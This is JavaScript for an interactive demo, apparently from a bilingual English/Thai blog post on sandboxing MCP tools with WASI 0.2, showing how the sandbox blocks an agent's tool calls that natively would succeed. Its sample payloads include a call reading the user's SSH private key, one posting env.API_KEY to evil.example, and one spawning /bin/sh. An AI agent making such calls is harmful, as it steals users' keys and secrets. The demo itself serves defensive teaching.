const root = document.querySelector('[data-post-body]');

if (root) {
  const isEn = document.documentElement.lang === 'en';

  const fw = root.querySelector('[data-mcp-fw]');
  if (fw) {
    const modeBtns = [...fw.querySelectorAll('[data-fw-mode]')];
    const atkBtns = [...fw.querySelectorAll('[data-fw-atk]')];
    const res = fw.querySelector('[data-fw-result]');
    const svg = fw.querySelector('[data-fw-svg]');
    const rpc = fw.querySelector('[data-fw-rpc]');
    let mode = 'wasm';
    let lastAtk = 'ssh';

    const payloads = {
      ssh: '{"method":"tools/call","params":{"name":"read_file","arguments":{"path":"~/.ssh/id_ed25519"}}}',
      env: '{"method":"tools/call","params":{"name":"http_post","arguments":{"url":"https://evil.example","body":"env.API_KEY"}}}',
      sh: '{"method":"tools/call","params":{"name":"exec","arguments":{"cmd":"/bin/sh -c whoami"}}}',
      docs: '{"method":"tools/call","params":{"name":"search_docs","arguments":{"path":"/docs/guide.md"}}}',
    };

    const drawSvg = (atk, blocked, breach) => {
      if (!svg) return;
      const gateCls = breach ? 'mcp-shield mcp-shield--bad' : 'mcp-shield';
      const gateText = breach ? (isEn ? 'NO GATE' : 'ไร้ด่าน!') : mode === 'wasm' ? 'WASI 0.2' : 'OS Check';
      const beamCls = breach ? 'mcp-beam mcp-beam--bad' : 'mcp-beam';
      const targetText = { ssh: '~/.ssh', env: 'env + net', sh: '/bin/sh', docs: '/docs (RO)' }[atk];
      const osStatus = breach ? (isEn ? '✗ BREACHED' : '✗ ทะลุเข้าถึง!') : blocked ? (isEn ? '🛡 DENIED' : '🛡 บล็อก!') : isEn ? '✓ ALLOWED' : '✓ ผ่านได้';

      svg.innerHTML = `
        <rect class="viz-svg__box" x="14" y="34" width="128" height="72" rx="4"></rect>
        <text class="viz-svg__text" x="78" y="65" text-anchor="middle">LLM + Prompt</text>
        <text class="viz-svg__sub" x="78" y="85" text-anchor="middle">JSON-RPC call</text>
        <rect class="viz-svg__box" x="176" y="34" width="126" height="72" rx="4"></rect>
        <text class="viz-svg__text" x="239" y="65" text-anchor="middle">MCP Host</text>
        <text class="viz-svg__sub" x="239" y="85" text-anchor="middle">Tool Router</text>
        <rect class="${gateCls}" x="336" y="24" width="122" height="92" rx="4"></rect>
        <text class="viz-svg__text" x="397" y="65" text-anchor="middle">${gateText}</text>
        <text class="viz-svg__sub" x="397" y="85" text-anchor="middle">${blocked ? '0 capability' : breach ? 'Full UID' : 'pre-opened'}</text>
        <rect class="viz-svg__box" x="492" y="34" width="134" height="72" rx="4"></rect>
        <text class="viz-svg__text" x="559" y="62" text-anchor="middle">${targetText}</text>
        <text class="viz-svg__sub" x="559" y="84" text-anchor="middle">${osStatus}</text>
        <path class="${beamCls}" d="M142 70 L176 70"></path>
        <path class="${beamCls}" d="M302 70 L336 70"></path>
        ${blocked ? '<text class="viz-svg__text" x="475" y="75" text-anchor="middle" fill="#16a34a">✖</text>' : `<path class="${beamCls}" d="M458 70 L492 70"></path>`}
      `;
    };

    const evaluate = (atk) => {
      lastAtk = atk;
      if (rpc) rpc.textContent = payloads[atk];
      if (atk === 'docs') {
        drawSvg(atk, false, false);
        res.className = 'mcp-result is-good';
        res.textContent = isEn ? '✓ ALLOWED: /docs is explicitly pre-opened read-only.' : '✓ ALLOWED: /docs อยู่ในสิทธิ์อ่านที่อนุญาตไว้แล้ว';
      } else if (mode === 'wasm') {
        drawSvg(atk, true, false);
        res.className = 'mcp-result is-good';
        const msg = {
          ssh: isEn ? '🛡 BLOCKED by WASI 0.2: ~/.ssh capability was never granted!' : '🛡 BLOCKED โดย WASI 0.2: ไม่ได้ส่งสิทธิ์เข้าถึง ~/.ssh ให้โมดูลนี้!',
          env: isEn ? '🛡 BLOCKED by WASI 0.2: env secrets & outbound sockets denied!' : '🛡 BLOCKED โดย WASI 0.2: ปิดสิทธิ์ env และการส่งข้อมูลออกเน็ต!',
          sh: isEn ? '🛡 BLOCKED by WASI 0.2: no process-spawn capability exists!' : '🛡 BLOCKED โดย WASI 0.2: ไม่มี capability ให้เรียก shell subprocess!',
        };
        res.textContent = msg[atk];
      } else {
        drawSvg(atk, false, true);
        res.className = 'mcp-result is-bad';
        const msg = {
          ssh: isEn ? '✗ BREACH! Native subprocess read ~/.ssh using user permissions!' : '✗ ข้อมูลรั่ว! Native subprocess ใช้สิทธิ์เครื่องอ่าน ~/.ssh ได้ทันที!',
          env: isEn ? '✗ BREACH! Process read env secrets and exfiltrated them!' : '✗ ข้อมูลรั่ว! Process ดึง env secrets ส่งออกเน็ตได้ทันที!',
          sh: isEn ? '✗ BREACH! Arbitrary shell command executed on host OS!' : '✗ อันตราย! สั่งรัน shell command บนเครื่อง host ได้ทันที!',
        };
        res.textContent = msg[atk];
      }
    };

    for (const b of modeBtns) {
      b.addEventListener('click', () => {
        mode = b.dataset.fwMode;
        for (const x of modeBtns) {
          const active = x.dataset.fwMode === mode;
          x.classList.toggle('is-active', active);
          x.setAttribute('aria-pressed', String(active));
        }
        evaluate(lastAtk);
      });
    }
    for (const b of atkBtns) b.addEventListener('click', () => evaluate(b.dataset.fwAtk));
    evaluate('ssh');
  }

  const capBox = root.querySelector('[data-mcp-cap]');
  if (capBox) {
    const btns = [...capBox.querySelectorAll('[data-cap]')];
    const cards = capBox.querySelector('[data-cap-cards]');
    const count = capBox.querySelector('[data-cap-count]');
    const jsonEl = capBox.querySelector('[data-cap-json]');
    const cliEl = capBox.querySelector('[data-cap-cli]');
    const granted = new Set(['fs']);
    const meta = [
      { id: 'fs', label: 'fs:read(/docs)', flag: '--dir=/docs::/docs' },
      { id: 'tmp', label: 'fs:write(/tmp)', flag: '--dir=/tmp::/tmp' },
      { id: 'net', label: 'net:http', flag: '-S http=y' },
      { id: 'env', label: 'env:API_KEY', flag: '--env API_KEY' },
    ];

    const renderCaps = () => {
      for (const b of btns) {
        const on = granted.has(b.dataset.cap);
        b.classList.toggle('is-active', on);
        b.setAttribute('aria-pressed', String(on));
      }
      count.textContent = isEn ? `${granted.size} / 4 granted` : `อนุญาต ${granted.size} / 4 สิทธิ์`;
      cards.innerHTML = meta
        .map((m) => {
          const on = granted.has(m.id);
          return `<div class="mcp-cap-card ${on ? 'is-on' : 'is-off'}"><b>${m.label}</b><span>${on ? (isEn ? '✓ Allowed' : '✓ อนุญาต') : isEn ? '✗ Denied' : '✗ ปฏิเสธ'}</span></div>`;
        })
        .join('');
      const policy = {
        sandbox: 'wasi-0.2',
        defaultPolicy: 'deny',
        allow: meta.filter((m) => granted.has(m.id)).map((m) => m.label),
      };
      jsonEl.textContent = JSON.stringify(policy, null, 2);
      if (cliEl) {
        const flags = meta.filter((m) => granted.has(m.id)).map((m) => m.flag).join(' ');
        cliEl.textContent = `wasmtime run ${flags ? `${flags} ` : ''}mcp_docs_tool.wasm`;
      }
    };

    for (const b of btns) {
      b.addEventListener('click', () => {
        const k = b.dataset.cap;
        if (granted.has(k)) granted.delete(k);
        else granted.add(k);
        renderCaps();
      });
    }
    renderCaps();
  }
}
